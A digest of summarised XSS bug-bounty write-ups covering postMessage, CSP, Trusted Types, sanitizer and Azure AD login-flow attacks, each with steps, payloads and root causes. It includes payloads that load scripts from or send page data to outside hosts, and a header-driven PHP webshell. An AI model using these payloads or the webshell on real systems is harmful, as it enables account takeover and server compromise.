## postMessage iframe-resize style injection - stealing the dynamic type ID from legitimate messages

**Target:** chat-widget iframe integration (Turkish write-up; target redacted; the class still reproduces in 100+ places per the author)

**Severity/Bounty:** reported; fix scoped the type ID to the chat iframe only

1. Map the surface: open the browser console and enumerate the message event listeners on the page; identify the sinks each listener feeds (innerHTML, style assignment, eval-like paths) and the conditions that gate them (usually a check on the message type field).
2. Find the trigger: an iframe-resize handler gated ONLY by a type check - send window.postMessage({'type':'<the-type>','event':'iframe-resize','style':'<payload>'},'*') from the console.
3. The style value is injected into a <style> context - break out with </style><img src=a onerror=alert(document.domain)><style> (the trailing <style> re-opens the context so the page keeps rendering).
4. Exploitation hurdle: the type value is dynamically generated per session - static payloads die. Solve it by OBSERVING the legitimate messages: the parent page and the chat iframe exchange postMessages that carry the current type value; capture it from those messages and replay it in your payload.
5. Deliver: host the exploit on an attacker page that embeds/opens the target and fires the postMessage with the stolen type.
6. The vendor fix (instructive): they did not sanitize the style sink - they scoped the type ID so it is only shared with the chat iframe, making outside messages fail the type check.
7. Technique: (1) for postMessage XSS the workflow is: enumerate listeners -> find the sink -> satisfy the gate condition -> break out of the sink context; (2) dynamic gates (per-session type IDs, tokens in messages) are beaten by harvesting the value from the legitimate message traffic rather than predicting it; (3) style-assignment sinks break out with </style><img onerror>; (4) even unfixed-by-sanitization targets (100+ still self-XSS-only per the author) show this handler pattern is everywhere chat widgets live - check the gate scope, not just the sink.

Root cause: A message event listener trusted postMessage data after checking only a dynamically generated type field, and passed the style value into an HTML style context without sanitization, allowing cross-origin script execution once the type value was harvested from legitimate traffic.

> Source: https://grolar.medium.com/zday-olarak-buldu%C4%9Fum-postmessage-xss-zafiyetinin-analizi-4c81471e32e5

---

## ref_url response-flip - JSON API that switches to raw HTML reflection under special characters

**Target:** ondc-seller-reg.paytm.com/login (Paytm bug bounty)

**Severity/Bounty:** 13,000 INR + appreciation letter (HTML injection, then XSS upgrade)

1. Enumerate in-scope subdomains (subfinder/assetfinder) and land on https://ondc-seller-reg.paytm.com/login - a JSON API-driven login page.
2. Probe the ref_url parameter with unwanted special characters and byte codes: the API response CHANGES FORMAT - from JSON to plain text/HTML - and the parameter value is reflected raw in the body.
3. Confirm HTML injection with a phishing-shaped payload in the POST body: an h1 heading (fake offer text), an anchor to your PoC host, an img tag, and a trailing HTML comment - all accepted and rendered.
4. Initial WAF: plain XSS payloads from the cheat sheet were firewalled when sprayed via Intruder; the HTML-injection shape passed.
5. Report the HTML injection first (acknowledged); then keep testing WAF-bypass XSS variants until one triggers full script execution - update the ticket; reward 13,000 INR plus an appreciation letter.
6. Technique: (1) response-format flips are an XSS entry signal - when an API returns JSON normally but degrades to text/html reflection on malformed input, the error/reflection path often lacks the encoding discipline of the happy path; (2) test the ERROR branches of API params, not just the valid ones; (3) report the HTMLi immediately (it is already a phishing vector), then upgrade the same report when a WAF bypass lands - one finding, two payouts of credibility; (4) Intruder-spraying the PortSwigger XSS cheat sheet is a legitimate first pass against weak WAFs.

Root cause: The login API reflected the ref_url parameter without encoding on its non-JSON error path, and the WAF failed to block HTML and script injection in that response format, enabling phishing-grade HTML injection and cross-site scripting.

> Source: https://mufazmi.medium.com/how-i-found-a-vulnerability-in-paytm-and-received-a-bounty-d580ea14e9a8

---

## Asymmetric authz - reads 403 but the email-template WRITE accepts the victim's eventID (self-XSS becomes stored XSS)

**Target:** event-organizer platform (event managers manage events and registrants)

**Severity/Bounty:** all-users stored XSS -> full platform account takeover

1. Create two accounts with distinct customer data (attacker and victim perspectives) and map how the app authorizes data access.
2. Direct IDOR on data reads: swapping the eventID to the victim's returns 403 - the read path is protected.
3. Find the email-template editor: it submits a JSON body wrapped in a URL-encoded json parameter that carries the template text AND the eventID.
4. Self-XSS first: on YOUR OWN eventID, inject <img/src=x onload=confirm(1)> into the template text - it stores and fires on your preview (decode the URL-encoded json param, inject, re-encode).
5. The write-path IDOR: change the eventID inside the json parameter to the VICTIM's eventID - the server returns 200 with a null body - the payload now lives in the VICTIM's email template.
6. Every time the victim's account renders or sends that template, the stored XSS fires; eventIDs are numeric and enumerable, so every user's account is reachable - full account takeover across the platform.
7. Technique: (1) read-path 403s say NOTHING about the write path - test every mutation (update, save, template edit, webhook config) with the same swapped identifiers; (2) self-XSS plus an IDOR-able write endpoint equals stored XSS in the victim context - the two cheap bugs compose into a critical; (3) URL-encoded JSON parameters (json=%7B...%7D) must be decoded, modified, and re-encoded to reach the injectable fields; (4) a 200-with-null-body on a cross-object write is the silent-success signature - always verify from the victim account.

Root cause: The email-template update endpoint authorized the write against the eventID without verifying ownership (unlike the read path), allowing an attacker to store XSS payloads in arbitrary users' email templates and take over any account.

> Source: https://medium.com/@zack0x01_/how-ive-found-idor-xss-all-users-account-takeover-a49d59cf5108

---

## WordPress contact-form plugin audit - 7 stored-XSS CVEs and the mass-detection pipeline

**Target:** WordPress contact-form plugins: ARForms, Formidable Forms, WPForms Pro, PDF Generator for Fluent Forms, Fluent Forms, weForms (7M+ installs combined; Wordfence bounty)

**Severity/Bounty:** 7 CVEs; ~$2,500 via the Wordfence bug bounty

1. Pick a saturated target class with an incentive program: WordPress contact-form plugins (Wordfence pays for unauthenticated blind stored XSS in plugins with large install bases).
2. Lab per plugin: install it in a local WordPress, create a form, embed it, and test every submission field UNAUTHENTICATED - the stored submission values render in the admin submissions view, so execution is blind (use a collector to confirm).
3. CVE-2023-6828 (ARForms <= 1.5.8, unauth): blind stored XSS via the arf_http_referrer_url parameter - the referrer is stored and rendered in the admin panel.
4. CVE-2023-6842 (Formidable Forms <= 6.7, admin+): stored XSS in Field Label/Description - the sanitizer is role-dependent; the split payload <img/s<script>rc<script>/oner<script>ror=prompt(8)> strips the inner script tags and reassembles into an img/onerror payload.
5. CVE-2023-6830 (Formidable Forms <= 6.7, unauth): HTML injection in submissions - a full-screen overlay with a redirect anchor (no script needed for phishing-grade impact).
6. CVE-2023-7063 (WPForms Pro 1.8.4-1.8.5.3, unauth): stored XSS in form submissions under a 65-character field limit - fit the payload with a loader: <svg/onload=jQuery.getScript('https://<host>') pulls the real payload from outside.
7. CVE-2023-6953 (PDF Generator for Fluent Forms <= 1.1.7, auth): stored XSS via an EMBED element with a base64 data:svg URI.
8. CVE-2023-6957 (Fluent Forms <= 5.1.9, contributor+): stored XSS via iframe srcdoc carrying HTML-entity-encoded script.
9. CVE-2024-0386 (weForms <= 1.6.21, unauth): stored XSS via the Referer header set to javascript:alert(1).
10. Mass detection: write per-version nuclei templates; enumerate WordPress + form-plugin installations with httpx/katana; for payload delivery the XSS Hunter payload was too large for the field limits - host a small loader JS with a PHP collector and Telegram notifications instead.
11. Technique: (1) form-plugin submission fields are blind stored XSS into the ADMIN submissions view - the admin opening the panel is the trigger, so always use a collector; (2) character-limited fields are beaten with a short loader (svg/onload + getScript); (3) sanitizers that strip script tags can often be split-and-reassembled (nest the stripped tag inside an attribute payload); (4) per-version nuclei templates + WP fingerprinting turn one CVE into a fleet of valid targets; (5) incentive programs (Wordfence) define the target list for you - match your audit class to who pays.

Root cause: The contact-form plugins stored and later rendered unescaped user-controlled values (referrer URL, field labels, submission fields, Referer header) in the administrator's submissions view, with sanitization that was absent, role-dependent, or bypassable by tag-splitting, enabling unauthenticated blind stored XSS across seven plugins.

> Source: https://dropn0w.medium.com/the-dark-side-of-contact-forms-how-i-identified-7-cves-in-wordpress-plugins-30f6111dfebf

---

## Pre-encrypting the payload - when the client encrypts inputs, replicate the algorithm

**Target:** admin subdomain found via dorking (redacted)

**Severity/Bounty:** reported; self-XSS escalated to victim-fired XSS

1. Google dork site:target.com intitle:admin reveals an unfamiliar admin subdomain with only a login page.
2. Enumerate before brute force: default credentials fail; page source gives nothing; the JS files reveal no extra paths; the tech stack is hidden behind a proxy; wayback URLs all redirect to login.
3. The forgot-password function reflects the submitted username in the response (User admin not found).
4. Basic payloads fail twice over: a regex on the username allows only alphanumeric characters, AND the input is ENCRYPTED client-side by a JS algorithm before submission (server responses come back as plain text).
5. Bypass both: reverse the client-side encryption function from the JS, then build a CSRF PoC page that directly submits the PRE-ENCRYPTED payload (the username admin</div><script>alert(1)</script>, encrypted with the site's own algorithm) - the regex and the encryption layer are both client-side, so a direct form POST skips them.
6. Victim clicks the PoC: the form auto-submits the encrypted payload to the forgot-password endpoint and the reflected XSS fires in the victim's browser.
7. Technique: (1) client-side encryption of request inputs is encoding, not a control - reverse the algorithm from the JS and submit the pre-encrypted value yourself; (2) client-side regex/charset validation is bypassed by any direct form submission (a CSRF PoC page), never by typing into the field; (3) error-message reflection (user X not found) is a reflection sink like any other - test it on forgot-password and login pages; (4) the CSRF-wrapped pre-encrypted submission turns a self-XSS into a victim-fired XSS without needing login.

Root cause: The forgot-password endpoint reflected the submitted username without output encoding, while both the character-set validation and the request encryption were implemented client-side only, so a directly submitted pre-encrypted payload bypassed both and executed in any visitor's browser.

> Source: https://medium.com/@pvnk24/this-is-how-i-escalated-self-xss-with-csrf-80113ab3080e

---

## CSP assigned per-path by the edge - URL-parser confusion routes the response to a relaxed policy

**Target:** Netlify (app.netlify.com image CDN)

**Severity/Bounty:** XSS on app.netlify.com; OAuth access_token theft (session credential)

1. Netlify sites expose an image-optimization endpoint /.netlify/images?url= that fetches whitelisted URLs server-side (same-origin by default; remote_images configured in netlify.toml with regexes - mistakes there are extra attack surface) and does NOT validate that the response is an image: HTML passes through with Content-Type: text/html.
2. For app.netlify.com the whitelist included their CDN domain (d33wubrfki0l68.cloudfront.net, hosting user uploads such as profile pictures).
3. Get HTML onto the whitelisted CDN: the account-logo upload validates images, but sending the multipart part with Content-Type: image/png while the filename is xss.html (containing script markup) bypasses the check - the CDN then serves the file as text/html.
4. Loading /.netlify/images?url=<CDN>/xss.html returns the payload BUT under an unbypassable CSP: script-src 'none' - the strict policy is attached specifically to this endpoint path.
5. KEY INSIGHT: other endpoints on the same host carry a relaxed CSP (nonce-based, permissive) - the strict CSP is applied by an edge layer path-matching (nginx location-style). Hunt for a URL PARSER CONFUSION between the CSP-assigning layer and the fetching backend: a path the edge does not match but the backend normalizes to /.netlify/images.
6. GET /./.netlify/images?... returned the same image-proxy response under the RELAXED CSP - but browsers normalize /./ before sending. Use URL ENCODING instead: /.netlify%2fimages?url=... - the browser does not normalize %2f, the edge's location match misses the path, and the backend decodes and routes it: the XSS executes under the relaxed policy.
7. PoC impact: steal the OAuth authorization code - window.open the api.netlify.com/auth GitHub flow and poll x.location.href on an interval; the returned access_token in the query parameter is effectively the session credential - account takeover.
8. The first fix was bypassed by simply prefixing an extra slash (//.netlify/images); Netlify's final fix removed arbitrary file upload on the CDN domain while leaving the parser confusion in place.
9. Technique: (1) image-CDN proxies (/.netlify/images, /_next/image, /_gatsby/image, /ipx) are HTML/SSRF pass-through candidates - check the whitelist regexes and the content-type validation; (2) when a strict CSP is bound to one path, probe for per-path policy assignment: encoded separators (%2f), dot segments (/./), and duplicate slashes can make the policy layer miss the match while the backend still normalizes and serves the same content; (3) upload validators that check the DECLARED multipart Content-Type instead of the file's magic bytes accept HTML with an image/* Content-Type; (4) OAuth flows that return the access_token in a URL can be harvested by an XSS on the app origin via window.open + location.href polling.

Root cause: The strict CSP (script-src 'none') was attached to the image-proxy endpoint by an edge layer that path-matched the literal /.netlify/images prefix, while the backend normalized URL-encoded variants (%2f, /./, //) to the same route - so parser-confused paths received the relaxed default CSP with the same HTML payload, and the whitelisted CDN accepted arbitrary HTML via a Content-Type-spoofed upload.

> Source: https://sudhanshur705.medium.com/bypassing-csp-via-url-parser-confusions-xss-on-netlifys-image-cdn-755a27065fd9

---

## Trusted Types defeated by a same-origin iframe without the CSP - policy minting in an unrestricted document

**Target:** MutantBedrog malvertising payload vs ad-site CSP (require-trusted-types-for 'script')

**Severity/Bounty:** in-the-wild malvertising redirect chain (Confiant research; Chrome: working as intended)

1. Context: the MutantBedrog malvertiser's client-side redirect payload contained repeated trustedTypes.createPolicy calls with passthrough sinks at EVERY stage of execution - a deliberate, spec-level CSP bypass built for ads rendered in same-origin ("friendly") iframes.
2. The mechanism: CSP - including require-trusted-types-for 'script' - is NOT propagated to iframes served over the network (it only inherits into local schemes like blob:/data:). A network-served same-origin iframe that did not receive the CSP header runs unrestricted.
3. From inside the unrestricted friendly iframe, the payload mints permissive policies on ITS OWN document: const W = top.window.trustedTypes.createPolicy('p', {createScriptURL: (url) => url}) - passthrough sinks that return the input unchanged.
4. It then creates script elements against top.document using the minted policy: el.src = W.createScriptURL('data:text/javascript,alert(1)'); top.document.body.appendChild(el) - the Trusted Types check passes because the policy object was created in the unrestricted document, and cross-document node adoption is explicitly permitted (Trusted Types spec 5.1 Cross-document vectors: it is possible to bypass Trusted Types if a malicious author creates a setup in which a restricted document colludes with an unrestricted one).
5. Multi-stage chain: each subsequently injected script re-mints the policy it needs for its next sink - createScript for inline script textContent, createHTML for innerHTML and srcdoc assignments (a srcdoc iframe built with U.createHTML('<script>...</script>')), createScriptURL for remote script src - so the payload keeps working even though the injected code operates on the protected top document.
6. Reproduction setup: parent page embedding a same-origin payload.html (friendly frame), CSP delivered via a meta tag require-trusted-types-for 'script'; direct top.document.createElement('script') with a data: src from the iframe is blocked by the policy, but the policy-minting variant executes.
7. Reported to Chrome as a browser logic bug; response: "Working as intended. CSP is not propagated to iframes served over network (only to local schemes)" - the Trusted Types spec itself cautions about cross-document vectors and suggests Origin Policy as the comprehensive mitigation.
8. Technique: (1) when testing a site protected by Trusted Types/CSP, enumerate its same-origin iframes (ad slots, embedded widgets, friendly frames) and check WHICH documents actually received the policy - any network-served same-origin frame is an unrestricted policy-minting ground for injections into top; (2) the bypass needs script execution in the unrestricted frame first (XSS in the ad/widget content), then escalates to full DOM control of the CSP-protected parent; (3) passthrough policies (createScriptURL: url => url) are the canonical mint; (4) this is why CSP is weak against same-origin threats in ad-serving environments - the parent's policy never constrains a network iframe that did not receive it.

Root cause: CSP and the require-trusted-types-for directive are only inherited by local-scheme documents, not by network-served iframes, so a same-origin iframe without the header can create passthrough Trusted Types policies in its own unrestricted document and use them to inject scripts, srcdoc iframes and innerHTML into the CSP-protected parent - a cross-document vector documented in the Trusted Types spec itself.

> Source: https://blog.confiant.com/the-curious-case-of-mutantbedrogs-trusted-types-csp-bypass-950b19a38b4f

---

## Hover-gated attribute XSS - enlarge the injected element with a full-screen fixed overlay so onmouseover fires

**Target:** Dutch Tax Administration (Belastingdienst subdomain, WordPress + Search & Filter plugin)

**Severity/Bounty:** accepted, Hall of Fame + trophy (VDP)

1. Filter the live subdomain set by tech stack (httpx -td | grep PHP/WordPress/Apache) and harvest parameters from the survivors.
2. Probe reflections with kxss (automated) plus qsreplace "<h1>Test</h1>" through a Burp-proxied httpx (manual verification of the reflected tag context).
3. Triage the reflected params by context: most were filtered; one allowed the double-quote - the value reflected inside an <a href="..."> attribute (WordPress Search & Filter params _sfm_belastingsoort / _sft_message_types).
4. Break out of the attribute with a quote and an event handler: _sfm_belastingsoort=" onmouseover=alert(1) - the payload lands but hovering the small link just refreshes the page before the handler fires.
5. Enlarge the hover area with an injected style: %20"style="display:block; position:fixed; top:0; left:0; z-index:99999; width:9999px; height:9999px;" onmouseover="alert(document.domain) - the fixed full-viewport overlay guarantees any mouse movement crosses the element, firing the handler before the page can refresh.
6. Technique: (1) when the injection context only offers hover-gated event handlers (onmouseover) on a small or self-refreshing element, inject display:block; position:fixed; top:0; left:0; z-index:99999; width/height ~9999px to turn the whole viewport into the trigger; (2) WordPress Search & Filter plugin parameters (_sfm_*, _sft_*) are reflection points on WP sites; (3) the recon funnel (tech-stack filter, then param harvest, then context triage of what each reflection allows) is what isolates the one exploitable param.

Root cause: The WordPress Search & Filter parameters were reflected into an href attribute without encoding double-quotes, allowing attribute breakout; no script execution was needed because an injected inline style could enlarge the hover-gated element to cover the viewport, making the onmouseover handler reliably triggerable.

> Source: https://chinmayarana.medium.com/my-story-of-hacking-dutch-government-by-chinmaya-rana-b54ea26c92dd

---

## Template-literal ${} executes inside the string even when the backtick breakout is escaped - plus colon-blacklist diagnosis and &colon; innerHTML decode

**Target:** Intigriti program (customizable promotion subdomain; two findings, one 4-digit High bounty)

**Severity/Bounty:** high (4-digit bounty; second report pending)

1. Test a parameterized reflection with asdf"<> in every field; notice one param reflected twice - HTML-escaped in a <p> tag AND raw inside a <script> template literal: window.title = `${companyName} | asdf&quot;&lt;&gt;`.
2. Try the backtick breakout - the sanitizer escapes it with a backslash (\`), keeping a`;alert(1) inside the string.
3. Skip the breakout entirely: template literals evaluate ${...} expressions IN-STRING - payload asdf${alert(1)} executes with no quotes or backticks needed.
4. Escalate past HttpOnly: the session cookie is scoped to the root domain (*.redacted.com), so JS on the promotion subdomain rides it in credentialed fetches to victim.redacted.com APIs - enumerate org users, extract Admin emails/IDs, change admin passwords (admins may change other users' passwords), exfil. Deliver via ${eval(atob('<base64>'))}.
5. Second bug on the same page - a custom HTML sanitizer: fuzz tags (<img>/<style>/<a> allowed) and attributes (event handlers blocked, javascript: scheme stripped).
6. Diagnose WHAT is blocked: href="aa" passes but href="a:a" is removed - a blacklist on colons not followed by //.
7. Bypass with the decode context: the tag is inserted via element.innerHTML(), which HTML-decodes entities - <a href="javascript&colon;alert(1)"> contains no literal colon pre-decode and becomes executable after innerHTML decodes &colon;.
8. Technique: (1) when a reflection lands in a template literal, test ${...} FIRST - breakout-escaping does not matter, expressions run inside the string; (2) diagnose blacklists by varying one component at a time (aa vs a:a isolates the colon rule); (3) when the sink is innerHTML/DOM insertion, entity-encode (&colon; &sol; &num;) the characters the filter blocks - the browser decodes them after the filter runs; (4) HttpOnly root-scoped cookies still ride cross-subdomain credentialed requests - XSS on any sibling subdomain is an API-usage primitive for ATO chains.

Root cause: The sanitizer escaped backticks (blocking string breakout) but allowed template-literal ${} expression syntax to execute inside the string, and separately its colon blacklist ran before the innerHTML DOM insertion HTML-decoded &colon; entities back into a javascript: URL scheme.

> Source: https://medium.com/@saltify/from-alert-1-to-account-takeover-a-story-of-4-digit-bounties-and-bypassing-html-sanitisers-dd8ca0ac502b

---

## Azure AD proofup.aspx XSS - params ride the login redirect chain, duplicate-id kills the auto-submit, PESTS theft becomes cross-user MFA registration

**Target:** Microsoft Azure AD login flow (login.microsoftonline.com -> account.activedirectory.windowsazure.com/proofup.aspx; MSRC, bounty awarded Feb 2025)

**Severity/Bounty:** MSRC bounty (full ATO via MFA method registration on any org user)

1. Map the login mechanism: work/school password-only accounts get redirected from login.microsoftonline.com to the legacy domain account.activedirectory.windowsazure.com/proofup.aspx (MFA setup enforcement) via a POST carrying flowtoken/request/canary/pru.
2. Observe the proofup response: it embeds an auto-submitted form POSTing to /securityinfo with PostRedirectArguments and PESTS - the token that identifies the user inside the MFA system.
3. Find the injection: the form's action URL reflects otherwise-undefined parameters - research x-client-Ver and x-client-SKU via Burp history/Wayback/search: they land as brkrVer and clientSku inside the action attribute. Quote-breakout works but > is encoded, and the form auto-submits (no time for event handlers).
4. Break the auto-submit: inject a duplicate id/name (id='x' name='x') BEFORE the original attributes - document.forms["registrationForm"] resolves to your input instead of the form, the auto-submit dies, and onfocus+autofocus+tabindex then fires reliably in all browsers.
5. Deliver at scale: pass x-client-ver=<payload> on the MAIN login URL (login.microsoftonline.com/{tenant}/oauth2/v2.0/authorize?...) - Microsoft forwards it through the whole redirect chain into proofup.aspx, so no CSRF form and no short token window is needed; tenant-id is discoverable via Google/Wayback or use {org}.onmicrosoft.com, and the /common/ endpoint targets any org's users.
6. Steal the identity: the payload exfiltrates every input tag on the page (btoa(innerHTML) to your server) - including PESTS and PostRedirectArguments.
7. Escalate cross-user: rebuild the auto-submit form on your own server with the VICTIM's captured parameter set (ALL of them together - replacing only PESTS fails) - visiting it lands you on the MFA setup page AS the victim: register your own authenticator method -> full account takeover.
8. Persistence: proofup.aspx caches the response (~80 minutes, PESTS cookie) - a request carrying the payload caches the XSS, so any victim reaching proofup.aspx within the window gets the payload executed in THEIR session context.
9. Technique: (1) follow parameters through REDIRECT CHAINS - values reflected on the final legacy page are injectable from the entry URL; (2) auto-submitted forms are not XSS-dead: kill the submit by shadowing the form's id/name lookup with duplicate attributes; (3) identity tokens embedded in auto-submit forms (PESTS-style) are ATO material when the whole parameter set is replayable; (4) check response caching on auth pages - a cached response makes reflected XSS fire in other users' sessions; (5) research undefined/undocumented params via Burp history, Wayback and search engines when the current UI never sends them.

Root cause: The legacy proofup.aspx page reflected client parameters (x-client-Ver/x-client-SKU) into the action attribute of an auto-submitted security-info form without encoding quotes, and the form carried the user's PESTS identity token, enabling script execution on the login domain, cross-user MFA method registration by replaying the full parameter set, and cached-response delivery to other users.

> Source: https://melotover.medium.com/escalating-impact-full-account-takeover-in-microsoft-via-xss-in-login-flow-f160fa79b008

---

## innerHTML sink makes CSP-bypass script tags inert - revive execution with iframe srcdoc wrapping a JSONP script source

**Target:** template-creation feature on a bug bounty target (CSP with nonce + script-src allowlist; unsanitized reflection in the delete-confirmation modal)

**Severity/Bounty:** XSS with cookie access demonstrated

1. Inject into the template-name field: the main page sanitizes the reflection - but the SAME value reflects unsanitized in a different page state: the delete-confirmation modal for that template (one injection, multiple render paths - check every page that re-displays the value).
2. Read the CSP: script-src carries a nonce and an allowlist (maps.googleapis.com, various CDN hosts), no unsafe-inline - inline scripts and event handlers will not run.
3. Run the CSP through CSP Evaluator: find an allowlisted host with a JSONP endpoint (here maps.googleapis.com/maps/api/js?callback=) - the standard CSP bypass is <script src="https://maps.googleapis.com/maps/api/js?key=x&callback=alert(1337)"></script>.
4. The payload reflects perfectly but nothing executes - the reflection lands via a DOM .innerHTML sink (class="step-content-inner-html"), and script tags assigned through innerHTML are INERT by specification.
5. Wrap the script in an iframe srcdoc: <iframe srcdoc="<script src='https://maps.googleapis.com/maps/api/js?callback=alert(document.cookie);'></script>"></iframe> - srcdoc content is parsed as a fresh document, so the script tag executes; without a sandbox attribute the iframe stays same-origin and the script reaches parent.document.
6. Result: alert(document.cookie) fires under the locked-down CSP.
7. Technique: (1) when a CSP-bypass script tag reflects but never fires, check the sink - innerHTML assignments make <script> inert; (2) iframe srcdoc restores script executability inside an innerHTML injection while remaining same-origin (avoid sandbox, or use sandbox="allow-scripts allow-same-origin" which equals no sandbox); (3) hunt JSONP endpoints in every allowlisted script host with CSP Evaluator before declaring a CSP unbreakable; (4) always re-test a sanitized reflection in OTHER UI states (confirm modals, delete dialogs, exports) - sanitization is usually per-render-path.

Root cause: The delete-confirmation modal rendered the template name through .innerHTML without sanitization, and the CSP allowed JSONP script sources from an allowlisted host, while the innerHTML sink's script inertness - the only remaining obstacle - was bypassable by wrapping the external script in a same-origin iframe srcdoc.

> Source: https://infosecwriteups.com/vaulting-over-a-innerhtml-sink-in-a-locked-down-csp-a628be8ba9dc

---

## Auto-firing XSS in hidden inputs - oncontentvisibilityautostatechange + display:block/content-visibility:auto

**Target:** example.com (redacted; p1 parameter reflected on /edit)

**Severity/Bounty:** reported (Bugcrowd)

1. Find the reflection: /edit?method=&service=&p1=evil reflects p1 inside a hidden input's value attribute: <input type="hidden" name="P1" value="evil"> - no output encoding.
2. The classic payload (accesskey="X" onclick="alert(1)") requires the victim to press Alt+Shift+X - Firefox-only, interaction-dependent, low reliability.
3. Auto-fire payload: break out of the value attribute with a leading double quote and inject both an event handler and a style: <input type="hidden" name="P1" value="evil"oncontentvisibilityautostatechange=alert(document.cookie) style=display:block;content-visibility:auto ">.
4. The style makes the hidden input a rendered block with content-visibility:auto, so the browser fires the contentvisibilityautostatechange event immediately - alert(document.cookie) executes with NO user interaction in Chrome, Edge, and Brave (does not fire in Firefox or Safari).
5. Technique: (1) oncontentvisibilityautostatechange is the current auto-firing event handler for elements that would otherwise never emit events (hidden inputs, invisible remnants) - it replaces interaction-dependent gadgets (accesskey) wherever the reflection allows both an event handler and a style attribute; (2) the payload needs BOTH parts: the handler AND the style that makes the element visibility-tracked; (3) browser support is Chromium-only (Chrome/Edge/Brave) - keep the accesskey variant as the Firefox fallback; (4) when a parameter reflects into an attribute of an invisible element, do not downgrade severity to "needs interaction" before trying visibility-event gadgets.

Root cause: The p1 parameter was reflected into the value attribute of a hidden input without output encoding, and the contentvisibilityautostatechange event fires automatically on visibility-tracked elements, allowing an injected handler plus style to execute script without any user interaction.

> Source: https://medium.com/@mhmodgm54/xss-in-hidden-input-without-user-interaction-acbd530c89b6

---

## Blind XSS in profile fields to admin-panel RCE - social-triggered firing plus a header-carrier PHP webshell

**Target:** redacted.com (bug bounty; user profiles, contact form, admin panel with file upload)

**Severity/Bounty:** admin-panel access + RCE demonstrated (/etc/passwd read)

1. Plant the blind XSS: inject an XSSHunter-armed payload (<script src=//your-xsshunter-url></script>) into profile fields (username, bio) that show no impact on the public site - the sink is usually the ADMIN rendering of the same fields.
2. Fire it socially: send the admin a message through the contact form ('problems with my account settings', include the account details) so the admin opens the user's settings page in the admin panel - two days later the XSSHunter callback returns the admin's cookies.
3. Use the stolen cookie to enter the admin panel; identify the exact vulnerable input by reverting to a benign alert payload and viewing the user settings as admin.
4. Attempt RCE via upload: a classic <?php system($_GET['eg']); ?> webshell at /admin/uploadfile/testing.php?eg=id returns 500 - the query-param shape is blocked or broken.
5. Switch the command carrier to an HTTP header: upload <?php system($_SERVER['HTTP_ACCEPT_LANGUAGE']); ?> and send the request with a custom header Accept-Language: cat /etc/passwd - it executes.
6. Technique: (1) profile-field blind XSS sinks live in ADMIN views - when public pages show nothing, force an admin visit via a support/contact pretext before declaring the payload dead; (2) when a $_GET webshell 500s, try $_SERVER['HTTP_<HEADER>']} carriers (Accept-Language, Referer, User-Agent) before giving up on the upload; (3) header-carried commands are absent from default access logs, which is both stealth and the reason log-based detections miss them; (4) the chain shape (blind XSS -> stolen admin cookie -> upload endpoint -> RCE) is the standard escalation ladder for profile-input blind XSS.

Root cause: Profile fields were rendered unsanitized in the admin panel (blind XSS), the admin session cookie lacked protection, and the admin file upload allowed PHP files whose command input was only filtered in the query-parameter form, leaving HTTP-header carriers (Accept-Language) executable.

> Source: https://is4curity.medium.com/from-blind-xss-to-rce-when-headers-became-my-terminal-d137d2c808a3

---

## JHipster stacks: Shodan-indexed apps, robots.txt API paths with mixed 401s, anonymous write endpoints, and the jhi-authenticationToken localStorage key

**Target:** Mauritanian government system (authorized black-box assessment; JHipster-based application)

**Severity/Bounty:** arbitrary JavaScript in admin browsers; theft of the JHipster session token (jhi-authenticationToken) from localStorage enabling admin impersonation; plus logical DoS via unlimited record insertion

1. Discover the stack via Shodan: query http.title:"Swagger UI" "JHipster" port:8080 (optionally hostname:.gov) - JHipster apps index with recognizable banners, and their SSL certificate data ties them to the owning organization even when the IP looks anonymous.
2. Read /robots.txt first: the JHipster app exposed several sensitive API paths there - collect every listed path.
3. Probe every robots-listed path for MIXED authorization (the BFLA sweep): most /api/* endpoints returned 401, but /api/statuts allowed BOTH anonymous GET (full records) and anonymous POST (record creation) - authorization was enforced per-endpoint, not per-route-family, so the unauthenticated surface has to be enumerated one path at a time.
4. Inject through the unauthenticated write: the nom field of the statuts record accepted raw HTML/JS without sanitization - a POST with an <img onerror=...> payload persists in the backend and renders when an authenticated ADMIN views the record list.
5. Steal the JHipster session token: JHipster stores its JWT in localStorage under the key jhi-authenticationToken - an XSS payload reading localStorage.getItem('jhi-authenticationToken') yields the admin bearer token (XSS-to-API escalation, not just cookie theft).
6. Check the CSP before crafting the payload: the API's Content-Security-Policy was script-src * data: 'unsafe-inline' 'unsafe-eval' blob: - script-src * plus unsafe-inline/unsafe-eval means inline event handlers AND external attacker-hosted scripts both execute; if CSP is this permissive, plain onerror payloads need no bypass work, and the report should cite the CSP as the enabling misconfiguration.
7. Note the secondary impact for the report: the same anonymous POST accepted null values, unlimited submissions, and no rate limiting - uncontrolled mass insertion = logical DoS (database flooding, admin UI crash under script-laden records).
8. Technique: (1) JHipster fingerprints to remember: jhi- prefixed cookies/localStorage keys, /api/ route family, Swagger UI on :8080, robots.txt listing API paths; (2) mixed-401 pattern means endpoint-level authz gaps hide among enforced siblings - enumerate ALL paths, not just the first 401; (3) JHipster's default token storage (localStorage, not cookies) turns any stored XSS into direct API-level impersonation with no HttpOnly obstacle; (4) Shodan title-dorks (Swagger UI + framework name) are the cheap lane into government/enterprise JHipster deployments.

Root cause: The JHipster application enforced authentication per-endpoint rather than per-route-family, leaving /api/statuts with anonymous read/write; the record fields were stored and rendered to admins without sanitization; and a permissive CSP (script-src * with unsafe-inline and unsafe-eval) removed the last barrier to payload execution.

> Source: https://medium.com/@eclipsedmarauder/from-shodan-to-securing-government-systems-bfla-stored-xss-write-up-ab3bfd4e703d
